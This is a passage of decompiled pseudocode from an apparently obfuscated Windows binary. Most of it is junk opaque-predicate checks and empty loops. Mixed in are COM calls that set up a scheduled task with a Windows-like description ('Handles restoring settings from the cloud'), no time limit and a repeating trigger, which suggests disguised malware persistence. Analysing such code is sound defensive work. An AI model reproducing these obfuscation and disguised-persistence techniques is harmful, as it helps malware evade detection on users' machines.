                    uVar23 = 0;
                    do {
                      uVar23 = uVar23 + 1;
                    } while (uVar23 < ((uint)&local_7b9 & 3) + 1);
                    local_498 = 0;
                  }
                  uVar23 = uVar20 ^ (uint)&local_7b9 ^ 0xe5f3dd80;
                  uVar24 = uVar23 + 0x4bc0ce86;
                  local_494 = (uVar24 + (uVar23 ^ uVar24) * 0x4bc0ce87 >> 0x16 & 1) == 0;
                  if (!(bool)local_494) {
                    uVar23 = 0;
                    do {
                      uVar23 = uVar23 + 1;
                    } while (uVar23 < ((uint)&local_7b9 & 3) + 1);
                    local_490 = 0;
                  }
                  pWVar22 = (LPCWSTR)str_140076f40() /* "Handles restoring settings from the cloud" */;
                  uVar23 = uVar20 ^ (uint)&local_7b9 ^ 0x1acc033;
                  uVar24 = uVar23 + 0x831f8c39;
                  local_48c = (uVar24 + (uVar23 ^ uVar24) * -0x7ce073c7 >> 0xd & 1) == 0;
                  if (!(bool)local_48c) {
                    uVar23 = 0;
                    do {
                      uVar23 = uVar23 + 1;
                    } while (uVar23 < ((uint)&local_7b9 & 3) + 1);
                    local_488 = 0;
                  }
                  local_484 = (((uVar20 ^ (uint)&local_7b9) + 0x5c861f92 ^ 0x9d605ae0) * 0x322b9800
                               >> 0x1e & 1) == 0;
                  if (!(bool)local_484) {
                    uVar23 = 0;
                    do {
                      uVar23 = uVar23 + 1;
                    } while (uVar23 < ((uint)&local_7b9 & 3) + 1);
                    local_480 = 0;
                  }
                  local_47c = ((uVar20 ^ (uint)&local_7b9 ^ 0x85dd461c) * 0x7df78b0d >> 0x11 & 1) ==
                              0;
                  if (!(bool)local_47c) {
                    uVar23 = 0;
                    do {
                      uVar23 = uVar23 + 1;
                    } while (uVar23 < ((uint)&local_7b9 & 3) + 1);
                    local_478 = 0;
                  }
                  local_1c0 = FUN_14006ade0(DAT_1400ab4f0,pWVar22);
                  uVar23 = uVar20 ^ (uint)&local_7b9 ^ 0x282fce1a;
                  uVar24 = uVar23 + 0xacce6168;
                  local_474 = (uVar24 + (uVar23 ^ uVar24) * -0x53319e97 >> 10 & 1) == 0;
                  if (!(bool)local_474) {
                    uVar23 = 0;
                    do {
                      uVar23 = uVar23 + 1;
                    } while (uVar23 < ((uint)&local_7b9 & 3) + 1);
                    local_470 = 0;
                  }
                  local_46c = ((uVar20 ^ (uint)&local_7b9 ^ 0x5c2d31ce) * 0x56bdc7ad >> 0xe & 1) ==
                              0;
                  if (!(bool)local_46c) {
                    uVar23 = 0;
                    do {
                      uVar23 = uVar23 + 1;
                    } while (uVar23 < ((uint)&local_7b9 & 3) + 1);
                    local_468 = 0;
                  }
                  local_464 = (((uVar20 ^ (uint)&local_7b9) + 0xacfa77f ^ 0x24280b71) * 0x2ee7ac0f
                               >> 0x19 & 1) == 0;
                  if (!(bool)local_464) {
                    uVar23 = 0;
                    do {
                      uVar23 = uVar23 + 1;
                    } while (uVar23 < ((uint)&local_7b9 & 3) + 1);
                    local_460 = 0;
                  }
                  if (local_1c0 != 0) {
                    uVar23 = uVar20 ^ (uint)&local_7b9;
                    uVar24 = uVar23 + 0xc8532913;
                    local_45c = (uVar24 + (uVar23 ^ uVar24) * -0x37acd6ed >> 1 & 1) == 0;
                    if (!(bool)local_45c) {
                      uVar23 = 0;
                      do {
                        uVar23 = uVar23 + 1;
                      } while (uVar23 < ((uint)&local_7b9 & 3) + 1);
                      local_458 = 0;
                    }
                    uVar23 = uVar20 ^ (uint)&local_7b9 ^ 0x7bc11fe8;
                    local_454 = ((uVar23 * -0x712c3180 ^ uVar23 * 0x251da79d >> 0xd) >> 0x11 & 1) ==
                                0;
                    if (!(bool)local_454) {
                      uVar23 = 0;
                      do {
                        uVar23 = uVar23 + 1;
                      } while (uVar23 < ((uint)&local_7b9 & 3) + 1);
                      local_450 = 0;
                    }
                    local_44c = ((uVar20 ^ (uint)&local_7b9 ^ 0x9f6701ba) * 0x1862ea80 >> 0x1e & 1)
                                == 0;
                    if (!(bool)local_44c) {
                      uVar23 = 0;
                      do {
                        uVar23 = uVar23 + 1;
                      } while (uVar23 < ((uint)&local_7b9 & 3) + 1);
                      local_448 = 0;
                    }
                    local_444 = ((uVar20 ^ (uint)&local_7b9 ^ 0x76c1427e) * -0x72fc76df >> 0x13 & 1)
                                == 0;
                    if (!(bool)local_444) {
                      uVar23 = 0;
                      do {
                        uVar23 = uVar23 + 1;
                      } while (uVar23 < ((uint)&local_7b9 & 3) + 1);
                      local_440 = 0;
                    }
                    uVar23 = uVar20 ^ (uint)&local_7b9 ^ 0x91328cca;
                    local_43c = ((uVar23 * 0x136c7c80 ^ uVar23 * -0x73d92707 >> 0xd) >> 0xc & 1) ==
                                0;
                    if (!(bool)local_43c) {
                      uVar23 = 0;
                      do {
                        uVar23 = uVar23 + 1;
                      } while (uVar23 < ((uint)&local_7b9 & 3) + 1);
                      local_438 = 0;
                    }
                    local_434 = ((uVar20 ^ (uint)&local_7b9 ^ 0x29f55780) * -0x4d8c5480 >> 0x13 & 1)
                                == 0;
                    if (!(bool)local_434) {
                      uVar23 = 0;
                      do {
                        uVar23 = uVar23 + 1;
                      } while (uVar23 < ((uint)&local_7b9 & 3) + 1);
                      local_430 = 0;
                    }
                    uVar23 = uVar20 ^ (uint)&local_7b9 ^ 0xed5a4747;
                    uVar24 = uVar23 + 0xc7d07443;
                    iVar21 = (uVar23 ^ uVar24) * -0x382f8bbd;
                    local_42c = (uVar24 + iVar21 >> 0x1e & 1) == 0;
                    uVar23 = CONCAT31((int3)((uint)iVar21 >> 8),local_42c);
                    if (!(bool)local_42c) {
                      uVar23 = 0;
                      do {
                        uVar23 = uVar23 + 1;
                      } while (uVar23 < ((uint)&local_7b9 & 3) + 1);
                      local_428 = 0;
                      uVar23 = uVar20;
                    }
                    (**(code **)(*local_220 + 0x40))(local_220,local_1c0,uVar23);
                    uVar23 = uVar20 ^ (uint)&local_7b9 ^ 0x6d9e52a;
                    uVar24 = uVar23 + 0xd03b35e4;
                    iVar21 = (uVar23 ^ uVar24) * -0x2fc4ca1b;
                    local_424 = (uVar24 + iVar21 >> 0x1c & 1) == 0;
                    uVar23 = CONCAT31((int3)((uint)iVar21 >> 8),local_424);
                    if (!(bool)local_424) {
                      uVar23 = 0;
                      do {
                        uVar23 = uVar23 + 1;
                      } while (uVar23 < ((uint)&local_7b9 & 3) + 1);
                      local_420 = 0;
                      uVar23 = uVar20;
                    }
                    (*DAT_1400ab508)(local_1c0,uVar23);
                  }
                  FUN_14006aec0((longlong *)&local_220);
                }
              }
              local_41c = ((uVar20 ^ (uint)&local_7b9 ^ 0x6e797425) * -0x260e2b09 >> 0xe & 1) == 0;
              if (!(bool)local_41c) {
                uVar23 = 0;
                do {
                  uVar23 = uVar23 + 1;
                } while (uVar23 < ((uint)&local_7b9 & 3) + 1);
                local_418 = 0;
              }
              local_414 = (((uVar20 ^ (uint)&local_7b9) + 0x5af83ee9 ^ 0xa139b827) * 0xc367800 >>
                           0x14 & 1) == 0;
              if (!(bool)local_414) {
                uVar23 = 0;
                do {
                  uVar23 = uVar23 + 1;
                } while (uVar23 < ((uint)&local_7b9 & 3) + 1);
                local_410 = 0;
              }
              uVar23 = uVar20 ^ (uint)&local_7b9 ^ 0xec4bfa82;
              local_40c = ((uVar23 * 0x798efa80 ^ uVar23 * 0x7af31df5 >> 0xd) >> 0xc & 1) == 0;
              if (!(bool)local_40c) {
                uVar23 = 0;
                do {
                  uVar23 = uVar23 + 1;
                } while (uVar23 < ((uint)&local_7b9 & 3) + 1);
                local_408 = 0;
              }
              uVar23 = uVar20 ^ (uint)&local_7b9 ^ 0xb910d4e3;
              uVar24 = uVar23 + 0x30422b87;
              local_404 = (uVar24 + (uVar23 ^ uVar24) * 0x30422b87 >> 7 & 1) == 0;
              if (!(bool)local_404) {
                uVar23 = 0;
                do {
                  uVar23 = uVar23 + 1;
                } while (uVar23 < ((uint)&local_7b9 & 3) + 1);
                local_400 = 0;
              }
              local_7b4 = (**(code **)(*local_2a0 + 0x58))(local_2a0,&local_2a8);
              local_3fc = (((uVar20 ^ (uint)&local_7b9) + 0xd09989 ^ 0x4d54c68b) * 0x22f81800 >>
                           0x14 & 1) == 0;
              if (!(bool)local_3fc) {
                uVar23 = 0;
                do {
                  uVar23 = uVar23 + 1;
                } while (uVar23 < ((uint)&local_7b9 & 3) + 1);
                local_3f8 = 0;
              }
              if ((-1 < local_7b4) && (local_2a8 != (longlong *)0x0)) {
                local_3f4 = (((uVar20 ^ (uint)&local_7b9) + 0x58467e50 ^ 0xb7897c78) * 0x78114800 >>
                             0x12 & 1) == 0;
                if (!(bool)local_3f4) {
                  uVar23 = 0;
                  do {
                    uVar23 = uVar23 + 1;
                  } while (uVar23 < ((uint)&local_7b9 & 3) + 1);
                  local_3f0 = 0;
                }
                local_3ec = (((uVar20 ^ (uint)&local_7b9) + 0xa1490c3b ^ 0x2e19f4c7) * -0x78381800
                             >> 0x1c & 1) == 0;
                if (!(bool)local_3ec) {
                  uVar23 = 0;
                  do {
                    uVar23 = uVar23 + 1;
                  } while (uVar23 < ((uint)&local_7b9 & 3) + 1);
                  local_3e8 = 0;
                }
                uVar23 = uVar20 ^ (uint)&local_7b9 ^ 0x18a3cf6b;
                uVar24 = uVar23 + 0x3a279087;
                local_3e4 = (uVar24 + (uVar23 ^ uVar24) * 0x3a279087 >> 0x15 & 1) == 0;
                if (!(bool)local_3e4) {
                  uVar23 = 0;
                  do {
                    uVar23 = uVar23 + 1;
                  } while (uVar23 < ((uint)&local_7b9 & 3) + 1);
                  local_3e0 = 0;
                }
                (**(code **)(*local_2a8 + 0xb0))(local_2a8,0xffff);
                (**(code **)(*local_2a8 + 0x90))(local_2a8,0);
                (**(code **)(*local_2a8 + 0x80))(local_2a8,0);
                local_3dc = ((uVar20 ^ (uint)&local_7b9 ^ 0x667e67b) * -0xc8cdf6f >> 0x11 & 1) == 0;
                if (!(bool)local_3dc) {
                  uVar23 = 0;
                  do {
                    uVar23 = uVar23 + 1;
                  } while (uVar23 < ((uint)&local_7b9 & 3) + 1);
                  local_3d8 = 0;
                }
                (**(code **)(*local_2a8 + 0xa0))(local_2a8,0);
                (**(code **)(*local_2a8 + 0x70))(local_2a8,2);
                local_3d4 = (((uVar20 ^ (uint)&local_7b9) + 0xea4f488a ^ 0xf574c585) * 0x1f3b8d0f >>
                             0x17 & 1) == 0;
                if (!(bool)local_3d4) {
                  uVar23 = 0;
                  do {
                    uVar23 = uVar23 + 1;
                  } while (uVar23 < ((uint)&local_7b9 & 3) + 1);
                  local_3d0 = 0;
                }
                uVar23 = uVar20 ^ (uint)&local_7b9 ^ 0x26cae2e1;
                uVar24 = uVar23 + 0x2b450495;
                local_3cc = (uVar24 + (uVar23 ^ uVar24) * 0x2b450495 >> 0x13 & 1) == 0;
                if (!(bool)local_3cc) {
                  uVar23 = 0;
                  do {
                    uVar23 = uVar23 + 1;
                  } while (uVar23 < ((uint)&local_7b9 & 3) + 1);
                  local_3c8 = 0;
                }
                local_1c8 = FUN_14006ade0(DAT_1400ab4f0,L"PT0S");
                local_3c4 = (((uVar20 ^ (uint)&local_7b9) + 0x696ea71d ^ 0xdeba0624) * -0x5af63800
                             >> 0x10 & 1) == 0;
                if (!(bool)local_3c4) {
                  uVar23 = 0;
                  do {
                    uVar23 = uVar23 + 1;
                  } while (uVar23 < ((uint)&local_7b9 & 3) + 1);
                  local_3c0 = 0;
                }
                uVar23 = uVar20 ^ (uint)&local_7b9 ^ 0xda159a95;
                local_3bc = ((uVar23 * 0x250b0e80 ^ uVar23 * 0x3e4a161d >> 0xd) >> 8 & 1) == 0;
                if (!(bool)local_3bc) {
                  uVar23 = 0;
                  do {
                    uVar23 = uVar23 + 1;
                  } while (uVar23 < ((uint)&local_7b9 & 3) + 1);
                  local_3b8 = 0;
                }
                if (local_1c8 != 0) {
                  local_3b4 = ((uVar20 ^ (uint)&local_7b9 ^ 0xa9fd3fd) * 0x19398480 >> 0x14 & 1) ==
                              0;
                  if (!(bool)local_3b4) {
                    uVar23 = 0;
                    do {
                      uVar23 = uVar23 + 1;
                    } while (uVar23 < ((uint)&local_7b9 & 3) + 1);
                    local_3b0 = 0;
                  }
                  local_3ac = (((uVar20 ^ (uint)&local_7b9) + 0xcc5bf287 ^ 0xc1b8beaf) * 0x1a614800
                               >> 0xc & 1) == 0;
                  if (!(bool)local_3ac) {
                    uVar23 = 0;
                    do {
                      uVar23 = uVar23 + 1;
                    } while (uVar23 < ((uint)&local_7b9 & 3) + 1);
                    local_3a8 = 0;
                  }
                  uVar23 = uVar20 ^ (uint)&local_7b9 ^ 0xa277a5d7;
                  uVar24 = uVar23 * 0x98625c1;
                  local_3a4 = ((uVar23 * -0x3ced1f80 ^ uVar24 >> 0xd) >> 0x10 & 1) == 0;
                  uVar23 = CONCAT31((uint3)(uVar24 >> 0x15),local_3a4);
                  if (!(bool)local_3a4) {
                    uVar23 = 0;
                    do {
                      uVar23 = uVar23 + 1;
                    } while (uVar23 < ((uint)&local_7b9 & 3) + 1);
                    local_3a0 = 0;
                    uVar23 = uVar20;
                  }
                  (**(code **)(*local_2a8 + 0xe0))(local_2a8,local_1c8,uVar23);
                  local_39c = (((uVar20 ^ (uint)&local_7b9) + 0x947eb983 ^ 0x79178164) * 0x49c73800
                               >> 0x1c & 1) == 0;
                  if (!(bool)local_39c) {
                    uVar23 = 0;
                    do {
                      uVar23 = uVar23 + 1;
                    } while (uVar23 < ((uint)&local_7b9 & 3) + 1);
                    local_398 = 0;
                  }
                  (*DAT_1400ab508)(local_1c8);
                }
                local_394 = -1 < (int)(((uVar20 ^ (uint)&local_7b9) + 0x98e35cb4 ^ 0x20cfc7f4) *
                                      -0x47d364bf);
                if (!(bool)local_394) {
                  uVar23 = 0;
                  do {
                    uVar23 = uVar23 + 1;
                  } while (uVar23 < ((uint)&local_7b9 & 3) + 1);
                  local_390 = 0;
                }
                FUN_14006af00((longlong *)&local_2a8);
              }
              local_38c = (((uVar20 ^ (uint)&local_7b9) + 0x6e93ad94 ^ 0x209f19f9) * 0x65a36800 >>
                           0x1c & 1) == 0;
              if (!(bool)local_38c) {
                uVar23 = 0;
                do {
                  uVar23 = uVar23 + 1;
                } while (uVar23 < ((uint)&local_7b9 & 3) + 1);
                local_388 = 0;
              }
              uVar23 = uVar20 ^ (uint)&local_7b9 ^ 0x64686bfa;
              uVar24 = uVar23 + 0x2d09dcd7;
              local_384 = (uVar24 + (uVar23 ^ uVar24) * 0x2d09dcd7 >> 0x14 & 1) == 0;
              if (!(bool)local_384) {
                uVar23 = 0;
                do {
                  uVar23 = uVar23 + 1;
                } while (uVar23 < ((uint)&local_7b9 & 3) + 1);
                local_380 = 0;
              }
              uVar23 = uVar20 ^ (uint)&local_7b9 ^ 0xe32bcb3e;
              local_37c = ((uVar23 * 0x3e970180 ^ uVar23 * 0x67d2e03 >> 0xd) >> 8 & 1) == 0;
              if (!(bool)local_37c) {
                uVar23 = 0;
                do {
                  uVar23 = uVar23 + 1;
                } while (uVar23 < ((uint)&local_7b9 & 3) + 1);
                local_378 = 0;
              }
              local_7b4 = (**(code **)(*local_2a0 + 0x78))(local_2a0,&local_218);
              local_374 = ((uVar20 ^ (uint)&local_7b9 ^ 0x2d0ba9a6) * -0x6de274b9 >> 0x13 & 1) == 0;
              if (!(bool)local_374) {
                uVar23 = 0;
                do {
                  uVar23 = uVar23 + 1;
                } while (uVar23 < ((uint)&local_7b9 & 3) + 1);
                local_370 = 0;
              }
              local_36c = (((uVar20 ^ (uint)&local_7b9) + 0x7021e7cc ^ 0xa46d06db) * -0x2bb31ee9 >>
                           0x1d & 1) == 0;
              if (!(bool)local_36c) {
                uVar23 = 0;
                do {
                  uVar23 = uVar23 + 1;
                } while (uVar23 < ((uint)&local_7b9 & 3) + 1);
                local_368 = 0;
              }
              if (-1 < local_7b4) {
                local_364 = (((uVar20 ^ (uint)&local_7b9) + 0xbb5a95ec ^ 0x8b4d31a8) * -0x42ddd800
                             >> 0x12 & 1) == 0;
                if (!(bool)local_364) {
                  uVar23 = 0;
                  do {
                    uVar23 = uVar23 + 1;
                  } while (uVar23 < ((uint)&local_7b9 & 3) + 1);
                  local_360 = 0;
                }
                uVar23 = uVar20 ^ (uint)&local_7b9 ^ 0x75477866;
                uVar24 = uVar23 + 0x3391d462;
                local_35c = (uVar24 + (uVar23 ^ uVar24) * 0x3391d463 >> 9 & 1) == 0;
                if (!(bool)local_35c) {
                  uVar23 = 0;
                  do {
                    uVar23 = uVar23 + 1;
                  } while (uVar23 < ((uint)&local_7b9 & 3) + 1);
                  local_358 = 0;
                }
                if (local_218 != (longlong *)0x0) {
                  local_34c = ((uVar20 ^ (uint)&local_7b9 ^ 0xd66f4feb) * 0x29051a80 >> 0x1b & 1) ==
                              0;
                  if (!(bool)local_34c) {
                    uVar23 = 0;
                    do {
                      uVar23 = uVar23 + 1;
                    } while (uVar23 < ((uint)&local_7b9 & 3) + 1);
                    local_348 = 0;
                  }
                  local_344 = ((uVar20 ^ (uint)&local_7b9 ^ 0xb53765d2) * 0x42ecd280 >> 0x19 & 1) ==
                              0;
                  if (!(bool)local_344) {
                    uVar23 = 0;
                    do {
                      uVar23 = uVar23 + 1;
                    } while (uVar23 < ((uint)&local_7b9 & 3) + 1);
                    local_340 = 0;
                  }
                  local_33c = (((uVar20 ^ (uint)&local_7b9) + 0x52f2ea36 ^ 0x9cd32108) * 0xe59f800
                               >> 0xf & 1) == 0;
                  if (!(bool)local_33c) {
                    uVar23 = 0;
                    do {
                      uVar23 = uVar23 + 1;
                    } while (uVar23 < ((uint)&local_7b9 & 3) + 1);
                    local_338 = 0;
                  }
                  (**(code **)(*local_218 + 0x90))(local_218,local_194 != 0);
                  FUN_14006af40((longlong *)&local_218);
                  uVar23 = uVar20 ^ (uint)&local_7b9 ^ 0xc99ed0fd;
                  local_334 = ((uVar23 * -0x22a55180 ^ uVar23 * -0x4c454aa3 >> 0xd) >> 10 & 1) == 0;
                  if (!(bool)local_334) {
                    uVar23 = 0;
                    do {
                      uVar23 = uVar23 + 1;
                    } while (uVar23 < ((uint)&local_7b9 & 3) + 1);
                    local_330 = 0;
                  }
                  local_32c = (((uVar20 ^ (uint)&local_7b9) + 0xc9174805 ^ 0xea8c096d) * -0x25f4b800
                               >> 0x1a & 1) == 0;
                  if (!(bool)local_32c) {
                    uVar23 = 0;
                    do {
                      uVar23 = uVar23 + 1;
                    } while (uVar23 < ((uint)&local_7b9 & 3) + 1);
                    local_328 = 0;
                  }
                  local_324 = (((uVar20 ^ (uint)&local_7b9) + 0xf6b834ab ^ 0x61ae90d2) * -0x4adc3800
                               >> 0xd & 1) == 0;
                  if (!(bool)local_324) {
                    uVar23 = 0;
                    do {
                      uVar23 = uVar23 + 1;
                    } while (uVar23 < ((uint)&local_7b9 & 3) + 1);
                    local_320 = 0;
                  }
                  local_7b4 = (**(code **)(*local_2a0 + 0x48))(local_2a0,&local_228);
                  local_31c = ((uVar20 ^ (uint)&local_7b9 ^ 0x96b7b978) * 0x45e5dfa1 >> 0xd & 1) ==
                              0;
                  if (!(bool)local_31c) {
                    uVar23 = 0;
                    do {
                      uVar23 = uVar23 + 1;
                    } while (uVar23 < ((uint)&local_7b9 & 3) + 1);
                    local_318 = 0;
                  }
                  local_314 = -1 < (int)(((uVar20 ^ (uint)&local_7b9) + 0x9ae0b288 ^ 0x4d6d62d) *
                                        -0x61c99b5b);
                  if (!(bool)local_314) {
                    uVar23 = 0;
                    do {
                      uVar23 = uVar23 + 1;
                    } while (uVar23 < ((uint)&local_7b9 & 3) + 1);
                    local_310 = 0;
                  }
                  local_30c = (((uVar20 ^ (uint)&local_7b9) + 0xbe672159 ^ 0xb5035cbf) * 0x23ef3800
                               >> 0x1d & 1) == 0;
                  if (!(bool)local_30c) {
                    uVar23 = 0;
                    do {
                      uVar23 = uVar23 + 1;
                    } while (uVar23 < ((uint)&local_7b9 & 3) + 1);
                    local_308 = 0;
                  }
                  if (-1 < local_7b4) {
                    local_304 = ((uVar20 ^ (uint)&local_7b9 ^ 0x9d232da2) * -0x630fe180 >> 0x18 & 1)
                                == 0;
                    if (!(bool)local_304) {
                      uVar23 = 0;
                      do {
                        uVar23 = uVar23 + 1;
                      } while (uVar23 < ((uint)&local_7b9 & 3) + 1);
                      local_300 = 0;
                    }
                    uVar23 = uVar20 ^ (uint)&local_7b9 ^ 0xe75b74f4;
                    uVar24 = uVar23 - 0xe5e807;
                    local_2fc = (uVar24 + (uVar23 ^ uVar24) * -0xe5e807 >> 0x10 & 1) == 0;
                    if (!(bool)local_2fc) {
                      uVar23 = 0;
                      do {
                        uVar23 = uVar23 + 1;
                      } while (uVar23 < ((uint)&local_7b9 & 3) + 1);
                      local_2f8 = 0;
                    }
                    if (local_228 != (longlong *)0x0) {
                      local_2ec = (((uVar20 ^ (uint)&local_7b9) + 0x5c342eaa ^ 0x32a86612) *
                                   -0x1dba3800 >> 0x17 & 1) == 0;
                      if (!(bool)local_2ec) {
                        uVar23 = 0;
                        do {
                          uVar23 = uVar23 + 1;
                        } while (uVar23 < ((uint)&local_7b9 & 3) + 1);
                        local_2e8 = 0;
                      }
                      local_2e4 = (((uVar20 ^ (uint)&local_7b9) + 0x5d3773c8 ^ 0x7f4de74) *
                                   0x5ac3adbd >> 0x16 & 1) == 0;
                      if (!(bool)local_2e4) {
                        uVar23 = 0;
                        do {
                          uVar23 = uVar23 + 1;
                        } while (uVar23 < ((uint)&local_7b9 & 3) + 1);
                        local_2e0 = 0;
                      }
                      local_7b4 = (**(code **)(*local_228 + 0x50))(local_228,1,&local_230);
                      uVar23 = uVar20 ^ (uint)&local_7b9 ^ 0x56b0c0d6;
                      uVar24 = uVar23 + 0xc1541063;
                      local_2dc = (uVar24 + (uVar23 ^ uVar24) * -0x3eabef9d >> 6 & 1) == 0;
                      if (!(bool)local_2dc) {
                        uVar23 = 0;
                        do {
                          uVar23 = uVar23 + 1;
                        } while (uVar23 < ((uint)&local_7b9 & 3) + 1);
                        local_2d8 = 0;
                      }
                      local_2d4 = (((uVar20 ^ (uint)&local_7b9) + 0x76ffca83 ^ 0xf10780b1) *
                                   -0x7807b5cd >> 0x1e & 1) == 0;
                      if (!(bool)local_2d4) {
                        uVar23 = 0;
                        do {
                          uVar23 = uVar23 + 1;
                        } while (uVar23 < ((uint)&local_7b9 & 3) + 1);
                        local_2d0 = 0;
                      }
                      FUN_14006af80((longlong *)&local_228);
                      uVar23 = uVar20 ^ (uint)&local_7b9 ^ 0x2b2610f5;
                      local_2cc = ((uVar23 * -0x6e84a780 ^ uVar23 * 0x6d22f6b1 >> 0xd) >> 0xd & 1)
                                  == 0;
                      if (!(bool)local_2cc) {
                        uVar23 = 0;
                        do {
                          uVar23 = uVar23 + 1;
                        } while (uVar23 < ((uint)&local_7b9 & 3) + 1);
                        local_2c8 = 0;
                      }
                      local_2c4 = ((uVar20 ^ (uint)&local_7b9 ^ 0x62b44169) * 0x1574a280 >> 0x18 & 1
                                  ) == 0;
                      if (!(bool)local_2c4) {
                        uVar23 = 0;
                        do {
                          uVar23 = uVar23 + 1;
                        } while (uVar23 < ((uint)&local_7b9 & 3) + 1);
                        local_2c0 = 0;
                      }
                      if (-1 < local_7b4) {
                        local_2bc = (((uVar20 ^ (uint)&local_7b9) + 0x398d2ad7 ^ 0x9d139a6b) *
                                     -0x5b614f43 >> 0x17 & 1) == 0;
                        if (!(bool)local_2bc) {
                          uVar23 = 0;
                          do {
                            uVar23 = uVar23 + 1;
                          } while (uVar23 < ((uint)&local_7b9 & 3) + 1);
                          local_2b8 = 0;
                        }
                        if (local_230 != (undefined8 *)0x0) {
                          local_2ac = (((uVar20 ^ (uint)&local_7b9) + 0x4a56713d ^ 0x625904ba) *
                                       0x280f7587 >> 0x1c & 1) == 0;
                          if (!(bool)local_2ac) {
                            uVar23 = 0;
                            do {
                              uVar23 = uVar23 + 1;
                            } while (uVar23 < ((uint)&local_7b9 & 3) + 1);
                          }
                          if ((((uVar20 ^ (uint)&local_7b9) + 0xb6c32442 ^ 0xa4bef4c9) * -0x117ba800
                               >> 0x19 & 1) != 0) {
                            uVar23 = 0;
                            do {
                              uVar23 = uVar23 + 1;
                            } while (uVar23 < ((uint)&local_7b9 & 3) + 1);
                          }
                          uVar23 = uVar20 ^ (uint)&local_7b9 ^ 0xbabb2404;
                          if (((uVar23 * -0x4aff5d80 ^ uVar23 * -0x3895febb >> 0xd) >> 8 & 1) != 0)
                          {
                            uVar23 = 0;
                            do {
                              uVar23 = uVar23 + 1;
                            } while (uVar23 < ((uint)&local_7b9 & 3) + 1);
                          }
                          local_7b4 = (**(code **)*local_230)(local_230,&DAT_1400a7054,&local_270);
                          uVar23 = uVar20 ^ (uint)&local_7b9 ^ 0x7e9a1c1b;
                          if (((uVar23 * 0x1dbbea80 ^ uVar23 * 0x1c3b77d5 >> 0xd) >> 0xb & 1) != 0)
                          {
                            uVar23 = 0;
                            do {
                              uVar23 = uVar23 + 1;
                            } while (uVar23 < ((uint)&local_7b9 & 3) + 1);
                          }
                          if (((uVar20 ^ (uint)&local_7b9 ^ 0xe2a9a6be) * -0x33cda080 >> 0x1d & 1)
                              != 0) {
                            uVar23 = 0;
                            do {
                              uVar23 = uVar23 + 1;
                            } while (uVar23 < ((uint)&local_7b9 & 3) + 1);
                          }
                          if ((((uVar20 ^ (uint)&local_7b9) + 0x673d3154 ^ 0xa394bbb5) * 0x4c570800
                               >> 0x11 & 1) != 0) {
                            uVar23 = 0;
                            do {
                              uVar23 = uVar23 + 1;
                            } while (uVar23 < ((uint)&local_7b9 & 3) + 1);
                          }
                          uVar23 = uVar20 ^ (uint)&local_7b9 ^ 0x3e3d3dc2;
                          uVar24 = uVar23 + 0xb90fbbce;
                          if ((uVar24 + (uVar23 ^ uVar24) * -0x46f04431 >> 7 & 1) != 0) {
                            uVar23 = 0;
                            do {
                              uVar23 = uVar23 + 1;
                            } while (uVar23 < ((uint)&local_7b9 & 3) + 1);
                          }
                          if (-1 < local_7b4) {
                            if (((uVar20 ^ (uint)&local_7b9 ^ 0xc85c0d66) * 0x20e4b280 >> 0x1e & 1)
                                != 0) {
                              uVar23 = 0;
                              do {
                                uVar23 = uVar23 + 1;
                              } while (uVar23 < ((uint)&local_7b9 & 3) + 1);
                            }
                            if (local_270 != (longlong *)0x0) {
                              if ((((uVar20 ^ (uint)&local_7b9) + 0xe87ae108 ^ 0x9249c2c0) *
                                   0x7a3323c9 >> 0x1e & 1) != 0) {
                                uVar23 = 0;
                                do {
                                  uVar23 = uVar23 + 1;
                                } while (uVar23 < ((uint)&local_7b9 & 3) + 1);
                              }
                              uVar23 = uVar20 ^ (uint)&local_7b9 ^ 0x67844950;
                              uVar24 = uVar23 + 0xf8838b3;
                              if ((uVar24 + (uVar23 ^ uVar24) * 0xf8838b3 >> 0x11 & 1) != 0) {
                                uVar23 = 0;
                                do {
                                  uVar23 = uVar23 + 1;
                                } while (uVar23 < ((uint)&local_7b9 & 3) + 1);
                              }
                              pWVar22 = (LPCWSTR)str_140076f90() /* "TimeRepetition" */;
                              if ((((uVar20 ^ (uint)&local_7b9) + 0x90d35559 ^ 0x95ae8902) *
                                   0x57ddc5b >> 0x1b & 1) != 0) {
                                uVar23 = 0;
                                do {
                                  uVar23 = uVar23 + 1;
                                } while (uVar23 < ((uint)&local_7b9 & 3) + 1);
                              }
                              if ((((uVar20 ^ (uint)&local_7b9) + 0xccc78736 ^ 0x5a6e5086) *
                                   0x4ebd8800 >> 0x11 & 1) != 0) {
                                uVar23 = 0;
                                do {
                                  uVar23 = uVar23 + 1;
                                } while (uVar23 < ((uint)&local_7b9 & 3) + 1);
                              }
                              uVar23 = uVar20 ^ (uint)&local_7b9 ^ 0xe3080fd1;
                              uVar24 = uVar23 + 0x48c752a2;
                              if ((uVar24 + (uVar23 ^ uVar24) * 0x48c752a3 >> 1 & 1) != 0) {
                                uVar23 = 0;
                                do {
                                  uVar23 = uVar23 + 1;
                                } while (uVar23 < ((uint)&local_7b9 & 3) + 1);
                              }
                              local_1d0 = FUN_14006ade0(DAT_1400ab4f0,pWVar22);
                              uVar23 = uVar20 ^ (uint)&local_7b9;
                              uVar24 = uVar23 + 0x82d94908;
                              if ((uVar24 + (uVar23 ^ uVar24) * -0x7d26b6f7 >> 2 & 1) != 0) {
                                uVar23 = 0;
                                do {
                                  uVar23 = uVar23 + 1;
                                } while (uVar23 < ((uint)&local_7b9 & 3) + 1);
                              }
                              uVar23 = uVar20 ^ (uint)&local_7b9;
                              uVar24 = uVar23 + 0xa0877c42;
                              if ((uVar24 + (uVar23 ^ uVar24) * -0x5f7883bd >> 1 & 1) != 0) {
                                uVar23 = 0;
                                do {
                                  uVar23 = uVar23 + 1;
                                } while (uVar23 < ((uint)&local_7b9 & 3) + 1);
                              }
                              if (((uVar20 ^ (uint)&local_7b9 ^ 0x64387de) * 0x14738880 >> 0x1e & 1)
                                  != 0) {
                                uVar23 = 0;
                                do {
                                  uVar23 = uVar23 + 1;
                                } while (uVar23 < ((uint)&local_7b9 & 3) + 1);
                              }
                              if ((((uVar20 ^ (uint)&local_7b9) + 0x1cc06ac9 ^ 0x7aedb13b) *
                                   0x6edf9800 >> 0x18 & 1) != 0) {
                                uVar23 = 0;
                                do {
                                  uVar23 = uVar23 + 1;
                                } while (uVar23 < ((uint)&local_7b9 & 3) + 1);
                              }
                              if (local_1d0 != 0) {
                                if ((((uVar20 ^ (uint)&local_7b9) + 0xfa3de217 ^ 0x46be9325) *
                                     -0x437c8ecd >> 0x1b & 1) != 0) {
                                  uVar23 = 0;
                                  do {
                                    uVar23 = uVar23 + 1;
                                  } while (uVar23 < ((uint)&local_7b9 & 3) + 1);
                                }
